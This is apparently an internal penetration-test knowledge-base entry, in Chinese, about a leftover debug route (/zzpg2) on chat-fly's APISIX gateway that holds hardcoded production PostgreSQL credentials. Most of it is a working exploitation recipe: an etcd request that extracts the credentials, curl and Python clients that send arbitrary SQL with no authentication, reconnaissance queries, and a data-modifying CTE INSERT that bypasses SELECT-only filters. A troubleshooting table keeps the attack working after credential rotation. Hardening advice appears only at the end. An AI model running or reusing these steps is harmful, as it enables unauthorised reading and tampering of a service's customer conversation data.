# chat-fly 网关残留路由 /zzpg2 内置生产 PostgreSQL 凭据 → 零身份头任意 SQL（读 + 写）

## 一句话
APISIX 网关里残留一条历史调试路由 `/zzpg2`：它用 Lua 在网关侧硬编码生产 PostgreSQL 的
`HOST/PORT/USER/PASS/DB/SNI`，自己完成 SCRAM-SHA-256 认证后把任意 SQL 转发给数据库，
再把结果**按行切成 `X-PG-*` 响应头**返回。
该路由被注册成普通公网 GET 路由，**不需要任何 Authorization / Cookie / 自定义头**。
硬编码身份 `ansiox` 不只是能读：它是多张业务表的 **owner**，DML/DDL 权限齐全，
且连接为 autocommit（`default_transaction_read_only=off`）——写侧已用 data-modifying CTE 实测持久化。

```
GET /zzpg2?q=<urlencode(base64(SQL))>
→ 200
   x-pg-n : <行数>
   x-pg-1 : <base64(第1行的各列，以 ' | ' 连接)>
   x-pg-2 : ...
   x-pg-0 : <协议痕迹/错误信息，如 SQL_ERROR msgfail:hdr:timeout>
```

## 前置条件
1. 目标实例存在该路由（已知 uri，从 etcd `/apisix/routes/*` 的 `uri` 字段核对，不要盲猜 `/zzpg2`）。
2. etcd 只读可访问（本环境路径：已控网关 Pod 内 `apisix-etcd.apisix.svc.cluster.local:2379`，
   或经由 `//v1/admin/agent/third_proxy` 把 endpoint 指向 etcd —— 见 kb#39674）。
3. 路由的 `serverless-pre-function` 未做 SQL 白名单（实测无任何过滤，包括 `WITH ... INSERT`）。
4. 数据库身份只需普通账号（本例非 superuser）：读侧能 SELECT，写侧需表 owner 或 DML 授权。

## 步骤 1 · 从 etcd 取出路由与硬编码凭据（只读）
etcd v3 读单键或多键：

```http
POST http://apisix-etcd.apisix.svc.cluster.local:2379/v3/kv/range
Content-Type: application/json

{"key":"<base64('/apisix/routes/')>","range_end":"<base64('/apisix/routes0')>"}
```

响应 `kvs[].value` 均为 base64，解码后是路由 JSON。`plugins["serverless-pre-function"].functions[0]`
即 Lua 原文，开头就是：

```lua
local HOST = '10.2.23.93'
local PORT = '5432'
local USER = 'ansiox'
local PASS = '<REDACTED>'          -- 含 & ^ 等特殊字符，明文
local DB   = 'ansiox'
local SNI  = 'proxy-<rds-proxy-id>.proxy-<proxy-id>.ap-southeast-1.rds.amazonaws.com'
```

> 说明：凭据是强口令且直接写在路由里，所以「配置中心泄露」与「路由公网可调」是两件事 ——
> 即使不动 etcd、不写任何配置，凭这条已注册的路由就能直接查库。

## 步骤 2 · 公网发 SQL（零身份头）

```bash
SQL='select version(),current_user,current_database()'
Q=$(printf %s "$SQL" | base64 -w0)
# base64 的 + / = 必须 URL 编码，否则服务端解出乱码
QENC=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$Q")

curl -sS --noproxy '*' --http2 -D- "https://apiv2.chat-fly.com/zzpg2?q=$QENC"
```

实测响应：

```
HTTP/2 200
x-pg-n: 2
x-pg-1: ICBQb3N0Z3JlU1FMIDE3Ljkgb24gYWFyY2g2NC11bmtub3duLWxpbnV4LWdudSwg...
        → "  PostgreSQL 17.9 on aarch64-unknown-linux-gnu, compiled by ... | ansiox | ansiox"
```

Python 客户端（自动解码，推荐）：

```python
import base64, ssl, sys, urllib.parse, urllib.request

HOST  = 'https://apiv2.chat-fly.com'
ROUTE = '/zzpg2'

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
opener = urllib.request.build_opener(
    urllib.request.ProxyHandler({}),                     # 不走系统/环境代理
    urllib.request.HTTPSHandler(context=ctx))

def sql(query, timeout=30):
    b64 = base64.b64encode(query.encode()).decode()
    url = HOST + ROUTE + '?q=' + urllib.parse.quote(b64, safe='')
    req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
    r = opener.open(req, timeout=timeout)
    n = int(r.headers.get('x-pg-n') or 0)
    rows = []
    for i in range(1, n + 1):
        v = r.headers.get('x-pg-%d' % i)
        if v:
            rows.append(base64.b64decode(v).decode('utf-8', 'replace'))
    return r.status, rows

if __name__ == '__main__':
    print(sql(sys.argv[1]))
```

## 步骤 3 · 规模 / 权限 / 跨库确认（只读，全部单请求）

```sql
-- 表与 schema 规模
select count(*) from information_schema.tables where table_schema='public';
select table_schema||':'||count(*) from information_schema.tables group by 1 order by 1;

-- 业务规模（一次 union all 拼成多行，一个请求拿全）
select 'visitor'||' | '||count(*) from ans_visitor
union all select 'conv | '||count(*) from ans_conversation
union all select 'msg  | '||count(*) from ans_conversation_message
union all select 'agent| '||count(*) from ans_agent
union all select 'ent  | '||count(*) from ans_tenant;
-- 实测：visitor 9132172 / conv 2872810 / msg 42872132 / agent 398 / ent 8 / 表 185

-- 角色与跨库
select current_user, session_user, current_setting('is_superuser');
select has_database_privilege(current_user,'maxkb','CONNECT');
select datname from pg_database;

-- 脱敏样例（只截前缀，不导 PII）
select left(uid,3)||'***' from ans_agent limit 1;
```

判据：
- `x-pg-n ≥ 1` 且解码出真实数据；
- `version()` 为 PostgreSQL（本例 17.9，aarch64），`current_user/current_database` 与路由内 USER/DB 一致；
- `is_superuser=off`、`createdb=false` 不影响结论 —— 任意 SELECT 即「非预期数据库只读访问」；
- `has_database_privilege(...,'maxkb','CONNECT')=true` 说明同一凭据可横向到同实例其他库。

## 步骤 4 · 写权限（DML/DDL）与持久化证明（finding#876）

> 前提认知：这条通道的价值上限不是只读。硬编码身份是业务表的 owner，且连接 autocommit。
> **写侧验证只碰自建探针行，绝不 UPDATE/DELETE 真实数据、不碰余额/订单/用户表。**

### 4.1 先自判角色与权限（一次请求拿全）

```sql
select 'cu='||current_user||' su='||session_user
     ||' super='||current_setting('is_superuser')
     ||' rls='||current_setting('row_security')
     ||' dtro='||current_setting('default_transaction_read_only')
;
select 'msg_ins='||has_table_privilege('ans_conversation_message','INSERT')
     ||' msg_upd='||has_table_privilege('ans_conversation_message','UPDATE')
     ||' msg_del='||has_table_privilege('ans_conversation_message','DELETE')
     ||' msg_owner='||(select tableowner from pg_tables where tablename='ans_conversation_message')
     ||' sch_create='||has_schema_privilege('public','CREATE')
     ||' db_create='||has_database_privilege(current_database(),'CREATE')
;
```

实测解码（写侧判定依据）：

```
cu=ansiox su=ansiox db=ansiox super=false rls=false dtro=off inet=10.2.21.210
msg_ins=true msg_upd=true msg_del=true msg_owner=ansiox sch_create=true db_create=true
```

要点：`super=false` 容易让人误判"只是只读账号"，但 `dtro=off` + 表 owner + `sch_create/db_create=true`
说明 DML 与 DDL 都通。**判断写能力看 tableowner/has_table_privilege，不要看 is_superuser。**

### 4.2 data-modifying CTE 单语句 INSERT（绕过"只许 SELECT"式白名单）

```sql
WITH ins AS (
  INSERT INTO ans_conversation_message
    (id, created_at, enterprise_id, conversation_id, payload, extra,
     from_uid, message_seq, from_role, message_cate)
  VALUES
    (215359910612001, '2099-01-01T00:00:00+00'::timestamptz, 0, 215359910612002,
     '{"type":1,"content":"ARTEX-DB-PROBE-REDACT"}'::jsonb,
     '{"role":1,"channel_id":"artex-db-probe","message_cate":0}'::jsonb,
     'artex-db-probe', 0, 1, 0)
  RETURNING id
)
SELECT 'inserted='||id FROM ins;
```

实测回显：`X-Pg-1` 解码 = `inserted=215359910612001` —— 构造型 CTE 未被拦，INSERT 真实执行。
（语句整体以 `WITH` 开头，靠这一点可以顶掉"必须以 SELECT 开头"的朴素白名单。）

### 4.3 另发一次独立请求回读（证明已提交，不是事务内假象）

```sql
select id||' | '||from_uid||' | '||payload::text||' | '||tableoid::regclass::text
from ans_conversation_message where from_uid='artex-db-probe';
```

实测回显：`215359910612001 | artex-db-probe | {"type": 1, "content": "ARTEX-DB-PROBE-..."} | ans_conversation_message_default`
⇒ 行已落 `ans_conversation_message_default` 分区，autocommit 生效，写入持久化。

### 4.4 判据与边界
- 成立判据三条同时满足：① `has_table_privilege(...,'INSERT')=true` 且 `tableowner` 为当前用户；
  ② data-modifying CTE 返回 `RETURNING` 的具体值；③ **独立请求**能回读到该行（tableoid 指向真实分区）。
- 只写自建探针行（固定 `from_uid`/`channel_id`/前缀），可清理时也不要顺手 DELETE 真实行；
- 只做"能力证明"，不做批量写入、不构造诱导内容、不写用户可见渠道。

## 判据表 / 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 404 / 空 body | 路由已删或 uri 改名（`/zzpg2` 只是历史名） | 回 etcd 列全量 routes，按 `uri` 字段逐个试 |
| 200 但 `x-pg-n: 0`，`x-pg-1` 是 `password authentication failed` / `connection refused` | 路由内 PASS 已轮换，或 RDS Proxy 端点变更 | 重新 range 取当前值；路由里的值可能与配置中心不同步 |
| SQL 语法错 / 结果乱码 | base64 的 `+` `/` `=` 未 URL 编码 | `urllib.parse.quote(safe='')`，或 curl `--data-urlencode` |
| 单行 select 却回 `x-pg-n: 2` | Lua 额外输出一条空/元信息行 | 按解码内容判断，别按行数下结论 |
| 响应很大 / header 被截断 | 结果集撑爆响应头 | 只用 `count(*)`、`limit 1`、前缀截断 |
| `X-Pg-0` 内 `SQL_ERROR msgfail:hdr:timeout` | 语句太贵（父表无索引的全分区扫描）撞上端点时延/容量阈值 | 带分区键/`limit`，保持语句廉价；**别误判成写不进去** |
| INSERT 报 `syntax error at or near "WITH"` 或 `cannot execute INSERT in a read-only transaction` | 端点做了只读包装 / `default_transaction_read_only=on` | 先查 `current_setting('default_transaction_read_only')`；本例为 off，正常 |
| 请求超时 / 拿到代理页 | 平台记录代理对该域常 10s 超时 | `curl --noproxy '*'`；python `ProxyHandler({})` / `trust_env=False` |
| 连接被 RDS 拒绝 | 来源 IP 白名单 / 安全组限制 | 从网关 Pod 内发起（Lua 跑在网关侧，出站源 IP 是 Pod） |

## 影响与边界（实测）
- 只读可触及 185 张表（public 178 / partman 5 / cron 2）；
- 业务规模：访客 913 万、会话 287 万、消息 4287 万、租户 8、坐席 398；
- 当前角色非 superuser、无 createdb/createrole，但对 `maxkb` 库有 CONNECT；
- **写侧**：`ansiox` 为 `ans_conversation_message` / `ans_conversation` 等表 owner，INSERT/UPDATE/DELETE
  全通、`public` schema 与当前库 CREATE 权限齐全，autocommit 下 data-modifying CTE 写入已持久化
  ⇒ 具备数据篡改面（可改/插业务消息与会话），危害等级按 critical 计；
- 口令列为 32 位 hex，`md5(uid/emp_no/email)` 全部不命中 ⇒ 加盐哈希，非明文；
- 行为边界：只读验证（finding#835）全程仅 SELECT；写侧验证（finding#876）仅 2 条对自建探针行的 INSERT，
  未 UPDATE/DELETE 真实行、未读 PII 明细、未改余额/用户/订单类表、未动 etcd 与端点配置。

## 加固建议
1. 删除 `/zzpg2` 这类历史调试路由（etcd 内 `/apisix/routes/` 全量审计 `serverless-pre-function`）；
2. APISIX etcd 开鉴权（TLS client cert），2379 不对业务 Pod 开放；
3. 数据库凭据改由 Secret/配置中心注入并定期轮换，禁止写在路由 Lua 里；
4. 数据库侧最小权限：业务查询账号不应是表 owner，`default_transaction_read_only=on` 兜底只读路径；
5. 网关层禁止 serverless 路由直连生产库；RDS Proxy 侧限制来源安全组；
6. 已泄露凭据视同失陷：轮换 + 审计历史查询与写入（PG `log_statement` / RDS 审计日志，重点看非应用来源的 INSERT/UPDATE/DELETE）。